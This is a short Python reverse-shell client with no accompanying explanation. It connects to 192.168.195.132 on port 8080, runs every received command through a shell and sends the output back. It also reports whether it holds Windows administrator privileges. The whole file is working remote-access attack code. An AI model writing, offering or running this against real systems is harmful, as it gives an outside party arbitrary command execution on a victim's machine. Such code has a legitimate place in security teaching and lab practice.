import socket
import subprocess
import ctypes


def check_admin():
    """Check if running as admin"""
    try:
        if ctypes.windll.shell32.IsUserAnAdmin():
            return "[+] Running with ADMINISTRATOR privileges!"
        else:
            return "[-] Running with USER level privileges"
    except:
        return "[-] Could not determine privilege level"


def connect():
    Mysocket = socket.socket()
    Mysocket.connect(("192.168.195.132", 8080))

    while True:
        command = Mysocket.recv(1024).decode()

        if "terminate" in command:
            Mysocket.close()
            break

        elif command == "checkUserLevel":
            result = check_admin()
            Mysocket.send(result.encode())

        else:
            CMD = subprocess.Popen(command, shell=True,
                                   stdout=subprocess.PIPE,
                                   stderr=subprocess.PIPE)
            stdout = CMD.stdout.read()
            stderr = CMD.stderr.read()
            Mysocket.send(stdout + stderr)